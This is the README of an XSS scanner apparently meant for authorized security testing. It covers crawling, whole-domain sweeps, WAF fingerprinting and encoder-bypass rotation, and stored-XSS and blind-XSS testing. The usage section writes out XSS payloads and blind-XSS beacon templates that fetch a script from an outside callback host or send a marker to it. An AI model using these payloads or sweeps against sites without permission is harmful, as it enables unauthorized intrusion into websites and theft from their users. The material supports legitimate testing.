# xssferret 🦀

[![Rust](https://img.shields.io/badge/Rust-stable-orange?logo=rust)](https://rustup.rs)
[![License: MIT](https://img.shields.io/badge/License-MIT-blue.svg)](LICENSE)
[![Version](https://img.shields.io/badge/version-0.7.0-green.svg)](Cargo.toml)

A fast, single-binary Rust XSS scanner that combines the best techniques
from Dalfox, XSStrike, kxss/Gxss, Burp DOM Invader, XSS Hunter and
OWASP ZAP's spider — reflection analysis, context-aware payloads,
encoder-bypass rotation, DOM taint tracking, blind-XSS tooling and
headless-browser confirmation in one CLI.

```
 __  __ ____ ____  _____ ____  ____  ____  _____ _____
 \ \/ // ___/ ___||  ___| ____|  _ \|  _ \| ____|_   _|
  \  / \___ \___ \| |_  |  _| | |_) | |_) |  _|   | |
  /  \  ___) |__) |  _| | |___|  _ <|  _ <| |___  | |
 /_/\_\|____/____/|_|   |_____|_| \_\_| \_\_____| |_|
────────────────────────────────────────────────────────
  xssferret — Rust XSS scanner · authorized testing only
  Author  : Sunjid Ahmed
  GitHub  : https://github.com/r00tsunjid
  Version : 0.7.0
────────────────────────────────────────────────────────
```

**Author:** Sunjid Ahmed · **GitHub:** https://github.com/r00tsunjid

## ⚠️ Authorized testing only

Use this tool **only** on systems you own or have explicit written
permission to test (your own labs, CTFs, in-scope bug-bounty programs).
Scanning or injecting payloads into systems without authorization may be
illegal. The author accepts no liability for misuse.

## Features

| Feature | Inspired by |
|---|---|
| **Professional CLI theme** — gradient ASCII banner (author/GitHub/version) on startup + `--help`, colorized findings (`[VULN]` red, `[OK]` green, `[info]` cyan, `[warn]` yellow), styled progress steps + progress bar; honors `NO_COLOR`, `TERM=dumb` and non-TTY pipes (stdout/JSON stay clean), `--color auto\|always\|never`, `--no-banner` | Dalfox / XSStrike CLI |
| Reflection check + **per-char survival classification** (`raw` / `entity_encoded` / `url_encoded` / `stripped` / `transformed`, `--per-char`) | kxss / Gxss |
| **Multi-context detection** — every context a value lands in (HTML, attribute ×3, script, comment, URL attr, CSS), priority-ordered | XSStrike |
| Context-aware payload fuzzing across all contexts, confirmed only on verbatim unencoded reflection | XSStrike / Dalfox |
| **Encoder-bypass rotation** (`--encoders`): raw → HTML-entity → URL → case-toggle → JS-unicode → double-URL → null-byte | Dalfox |
| **Manual payload crafting** — `--payload` (repeatable), `--payload-file`, `--payload-template` with `{marker}`/`{callback}` placeholders on `scan`/`full`/`domain`, tried **before built-ins** (with encoder rotation when a WAF is detected); `payloads` command crafts variants via `--tag`/`--event`/`--attr`/`--js` and `--encode entity\|url\|double-url\|unicode\|case\|hex` | XSStrike / Dalfox custom payloads |
| **WAF fingerprinting** (Cloudflare, Akamai, Sucuri, Imperva, AWS WAF, ModSecurity) | XSStrike |
| GET, **POST form and POST JSON** parameter testing (`--post`, `--json`) | Dalfox |
| **Header reflection** check — User-Agent / Referer / X-Forwarded-For (`--scan-headers`) | XSS Hunter |
| **Same-origin crawler** — links, forms, `robots.txt`/`sitemap.xml` seeding, JS-mined API endpoints, concurrent fetching; `--render` loads each page in headless Chrome and collects links/forms from the **post-JS DOM** (SPA routes, JS-injected forms); `--render-interact` also **scrolls + clicks safe buttons/links**; `--depth` / `--include-subdomains` control scope | OWASP ZAP spider |
| **`domain` sweep** — one domain in, everything tested: deep crawl + robots/sitemap + JS mining + **built-in common-path probing** + **Wayback CDX archive URLs** + **parameter discovery** (common param names, reflection-confirmed), deduped, **all discovered URLs saved to `urls.txt` before scanning** (`--urls-out FILE`, `--urls-only` = fetch+save only, `--no-urls-out` to skip), then **all param'd URLs + GET/POST forms + DOM** scanned with progress + summary | gau/waybackurls + Dalfox + ZAP |
| **Stored-XSS second-order check** (`--stored`, `--stored-url`, `--stored-wait`) — inject marker+payload, re-fetch same + listing pages; listing/admin check pages are **auto-discovered from the crawl** when no `--stored-url` is given; `--verify` confirms execution on the listing page | Dalfox |
| **Built-in rate limiting** (`--rate-limit N` req/sec token bucket shared across threads; Chrome verify/render/dynamic page loads count one token each) + `--delay` | Dalfox |
| **DOM taint tracking** — reassignment/`+=`, concat, template literals, array/object members, destructuring, **function parameters + returns, closures**, known-sanitizer awareness + inline event-handler scan + **postMessage origin-check detector (CWE-346)** | Burp DOM Invader (static) |
| **Dynamic DOM scan** (`--dynamic` / `--dynamic-dom`) — instrumented headless Chrome, canary in `location.hash`/`search` traced into real sinks | Burp DOM Invader |
| **Headless-browser verification** (`--verify`) — payload must actually execute | Dalfox |
| **Blind XSS** — tokenised payloads, multi-context polyglot, DOM-snapshot capture, token→label persistence, built-in collector (`listen`) with **webhook notifications** (`--webhook`) and **tunnel helper** (`--tunnel cloudflared\|ngrok` spawns it if installed and prints the public callback URL) | XSS Hunter |
| Text / JSON / **HTML reports with remediation notes**, URL-list + stdin pipeline, `--threads` concurrency | Dalfox |

Accuracy rules: a finding is `reflected_unencoded` only when the exact
payload comes back unencoded; reflection alone is `reflection_only`;
static DOM hits are leads, not proof — confirm with `--dynamic` /
`--verify` before reporting.

## Install

Requires Rust (https://rustup.rs). `--verify` / `--dynamic` also need a
local Chrome/Chromium (auto-detected, or pass `--chrome-path`).

One command (installs the `xssferret` binary to `~/.cargo/bin`):

```bash
cargo install --git https://github.com/r00tsunjid/xssferret
xssferret --help
```

Or build from source:

```bash
git clone https://github.com/r00tsunjid/xssferret
cd xssferret
cargo build --release
# binary: target/release/xssferret
```

## Usage

```bash
# ONE DOMAIN IN, EVERYTHING TESTED: deep crawl + robots/sitemap + JS
# mining + common paths + Wayback CDX + parameter discovery, then scan
# ALL param'd URLs + forms + DOM (progress on stderr, summary in report)
xssferret domain example.com
xssferret domain example.com --include-subdomains --max-pages 500 --depth 6 \
  --threads 10 --rate-limit 5 --render-interact --verify --stored \
  --format html --output report.html
# opt out of pieces: --no-wayback --no-common-paths --no-param-discovery
# cap targets: --max-scan-targets 100 (default 0 = test everything found)
# Discovered URLs are saved to urls.txt (one per line, deduped) BEFORE
# scanning starts; rename it or fetch-only:
xssferret domain example.com --urls-out found-urls.txt
xssferret domain example.com --urls-only            # fetch + save urls.txt, no scan
xssferret domain example.com --urls-only --urls-out recon/urls.txt
xssferret domain example.com --no-urls-out          # don't write the file
# …then reuse the saved list any time:
xssferret scan --list urls.txt --threads 10

# Crawl: map links, forms, robots/sitemap seeds, JS endpoints
# (also saves discovered URLs to urls.txt; --urls-out FILE / --no-urls-out)
xssferret crawl "https://target.example/" --max-pages 40
xssferret crawl "https://target.example/" --urls-out crawl-urls.txt
# SPA? Render JS in headless Chrome first, politely (5 req/sec max)
xssferret crawl "https://target.example/" --max-pages 40 --render --rate-limit 5

# Scan: reflection + multi-context + payload fuzzing
xssferret scan "https://target.example/search?q=test"

# Deep scan: per-char classification, header reflection, encoder rotation,
# WAF hint, browser verification + dynamic DOM canary
xssferret scan "https://target.example/search?q=test" \
  --per-char --scan-headers --encoders --verify --dynamic-dom

# Stored XSS: inject, then re-check listing pages (+ browser-verify).
# No --stored-url? Listing/admin pages are auto-discovered by crawling.
xssferret scan "https://target.example/comment?msg=hi" --stored --verify

# POST form / JSON body parameters
xssferret scan "https://target.example/submit?msg=hi" --post
xssferret scan "https://target.example/api/comment?msg=hi" --post --json

# DOM XSS only (static taint + postMessage; add --dynamic for real browser)
xssferret dom "https://target.example/page" --dynamic

# Everything: crawl (JS-rendered), then scan every param'd URL + DOM
xssferret full "https://target.example/search?q=test" \
  --render --rate-limit 5 --format html --output report.html

# Authenticated, one param, JSON report
xssferret scan "https://target.example/profile?name=x" --param name \
  --cookie "session=abc123" --format json --output report.json

# Pipeline mode (gau / waybackurls style), concurrent
cat urls.txt | xssferret scan --list - --threads 10 --format json

# Blind XSS: generate tokenised payloads, run your own collector
xssferret blind --callback https://your-id.oast.site --label ticket_subject
xssferret listen --port 8000 --webhook https://hooks.slack.com/services/XXX
# no public IP? let xssferret spawn the tunnel and print the callback URL:
xssferret listen --port 8000 --tunnel cloudflared   # or --tunnel ngrok
# (needs cloudflared/ngrok installed; otherwise it prints install steps)
# …or inject blind payloads during a scan (opt-in)
xssferret scan "https://target.example/feedback?msg=hi" \
  --blind "https://your-id.oast.site" --blind-inject

# Manual payloads: tried BEFORE built-ins on scan/full/domain
# (encoder rotation auto-on for them when a WAF is detected)
xssferret scan "https://target.example/search?q=test" \
  --payload "<svg onload=alert(1)>" --payload "<details open ontoggle=alert(1)>"
xssferret scan "https://target.example/search?q=test" --payload-file my-payloads.txt
xssferret domain example.com --payload-file my-payloads.txt \
  --payload-template "<svg onload=fetch('{callback}/hit?m={marker}')>" \
  --blind "https://your-id.oast.site"
# my-payloads.txt: one payload per line, # comments ok, {marker}/{callback} expand

# Print / craft payloads only (no requests sent)
xssferret payloads --context attribute_double
xssferret payloads --context script --blind "https://your-id.oast.site"
# Craft variants: tag + event + attr + JS body, context breakout prefix
xssferret payloads --tag svg --event onload --attr "class=x" --js "alert(1)"
xssferret payloads --tag img --attr "src=x" --context attribute_double
xssferret payloads --tag details --event ontoggle
# Encode variants (repeatable): entity|url|double-url|unicode|case|hex
xssferret payloads --tag svg --encode entity --encode hex
xssferret payloads --payload "<svg onload=alert(1)>" --encode url
xssferret payloads --payload-template "<script src={callback}/x.js></script>" \
  --blind "https://your-id.oast.site" > crafted.txt
```

Run `xssferret <command> --help` for all options (`--timeout`, `--delay`,
`--chrome-path`, `--verify-timeout`, `--reflect-only`, …).

Global UI flags (any command): `--no-banner` hides the banner;
`--color auto|always|never` controls ANSI colors (`auto` = TTY only and
honors `NO_COLOR`; banner/progress go to stderr, so JSON reports and
payload piping on stdout stay clean).

## How it works

0. **Domain sweep** (`domain`) — Wayback CDX archive URLs + common-path
   probing seed a deep crawl; JS endpoints are mined; parameter
   discovery probes each unique path once with ~50 common param names
   (distinct markers, reflection = candidate); everything is deduped
   (path + param-name set). **All discovered URLs are written to
   `urls.txt`** (one per line, exact-deduped; `--urls-out FILE` to
   rename, `--no-urls-out` to skip) right after the crawl and again
   with parameter/form targets included — always **before scanning**.
   `--urls-only` stops there: fetch + save, no parameter discovery or
   scanning, ready for `xssferret scan --list urls.txt`. Otherwise
   **all** param'd URLs, GET/POST forms and DOM surfaces are scanned,
   with progress and a summary block.
1. **Crawl** (optional) — same-origin BFS seeded from `robots.txt` /
   `sitemap.xml`; forms and JS-mined endpoints (`fetch`, `axios`, `$.ajax`,
   XHR, `/api/` paths) are collected for follow-up. `--render` also loads
   every page in headless Chrome and extracts links/forms from the
   post-JS DOM, so SPA-injected routes and forms are found.
2. **Baseline + WAF fingerprint** — headers/cookies/body matched against
   known WAF signatures so you know when to rotate encoders.
3. **Reflection + context** — marker probe records *every* context it
   lands in; `--per-char` probes each meta-character individually between
   unique markers and classifies exactly what survived.
4. **Payload confirmation** — context payloads tried most-exploitable
   first; `--encoders` rotates encodings until the raw payload survives.
5. **DOM analysis** — taint tracking follows
   `location.hash` → variable → `innerHTML` through reassignments, `+=`,
   concat, template literals, array/object members, destructuring,
   function parameters/returns and closures, **across files** (inline +
   external same-origin scripts analysed together; known sanitizers like
   `DOMPurify.sanitize` clear taint), flags `postMessage` handlers
   using `event.data` without an `event.origin` check, and
   `--dynamic` confirms real flows in instrumented headless Chrome.
6. **Browser verification** (`--verify`) — confirmed payloads replayed
   with a unique alert marker; only real execution earns `verified: true`.
7. **Blind XSS** — tokenised beacons (incl. polyglot + DOM-snapshot
   capture) traceable via `blind_xss_tokens.json`; `listen` logs hits
   with label lookup to `blind_xss_hits.jsonl` and can POST each hit to
   a `--webhook` (Slack/Discord/generic JSON).
8. **Stored XSS** (`--stored`) — injects a unique marker + payload, then
   re-fetches the same URL and any `--stored-url` listing pages:
   payload verbatim = `stored_unencoded`, marker only =
   `stored_marker_only`. `--verify` loads the listing page in Chrome to
   confirm the stored payload actually executes.
9. **Rate limiting** — `--rate-limit N` is a token bucket (burst = N)
   shared across `--threads` and the crawler; `--delay` adds a fixed
   per-request pause on top.
10. **Report** — text, JSON (pipelines) or self-contained HTML with
   per-category remediation notes.

## Honest limitations

- Static DOM taint tracking is heuristic, not a full JS AST: it follows
  function params/returns, closures, concat/template literals,
  array/object/destructuring and **cross-file** flows (inline +
  external scripts together), but minified/framework internals
  (React/Vue render paths), dynamic imports and unknown sanitizers can
  still fool it — confirm with `--dynamic`.
- `--render` / `--render-interact` need a local Chrome/Chromium.
  Interact scrolls and clicks safe buttons/links (navigation
  suppressed, destructive labels and form submits skipped), but it
  does not log in (cookie/header auth only), type into fields, or
  solve CAPTCHAs — auth-gated SPA routes can still be missed.
- `--stored` auto-discovers listing/admin-looking pages from the
  crawl (or use `--stored-url`); a stored payload rendering only on a
  page the crawl never reached (e.g. a separate admin host) is missed.
- Blind XSS has no hosted SaaS: `listen --tunnel cloudflared|ngrok`
  spawns your installed tunnel binary and prints the callback URL, or
  use interact.sh / Burp Collaborator. `--webhook` notifies per hit.
- `--rate-limit` counts scanner/crawler HTTP requests plus one token
  per Chrome page load in this process; subresources a page fetches
  and other tools you run in parallel are not individually counted.
- `domain` Wayback CDX and common-path probing add requests before
  the crawl (`--no-wayback` / `--no-common-paths` to skip); archived
  URLs may be dead — they are crawl seeds/scan candidates, and dead
  ones simply fail to fetch. Parameter discovery only confirms
  *reflecting* params; non-reflecting stored/blind params need forms
  or manual testing.

## Roadmap

- [x] Headless-browser verification
- [x] Crawler + JS endpoint mining
- [x] POST / JSON parameter testing
- [x] WAF fingerprinting + encoder rotation
- [x] Dynamic DOM canary scan
- [x] Stored-XSS second-order check (inject, re-fetch listing pages)
- [x] JS-rendering crawler (`--render`)
- [x] Built-in rate limiting (`--rate-limit`)
- [x] Blind-XSS webhook notifications (`--webhook`)
- [x] `domain` sweep (Wayback CDX + common paths + parameter discovery)
- [x] Render interaction (`--render-interact` scroll/click)
- [x] Cross-file DOM taint, stored auto-discovery, Chrome rate-limit counting
- [x] Blind tunnel helper (`listen --tunnel cloudflared|ngrok`)
- [x] Discovered-URLs file (`domain`/`crawl --urls-out`, default `urls.txt`; `--urls-only`)
- [x] Professional CLI theme (banner + author/GitHub, colorized findings/progress, `NO_COLOR` aware)
- [x] Manual payload crafting (`--payload`/`--payload-file`/`--payload-template`, `payloads --tag/--event/--attr/--encode`)

## License

MIT
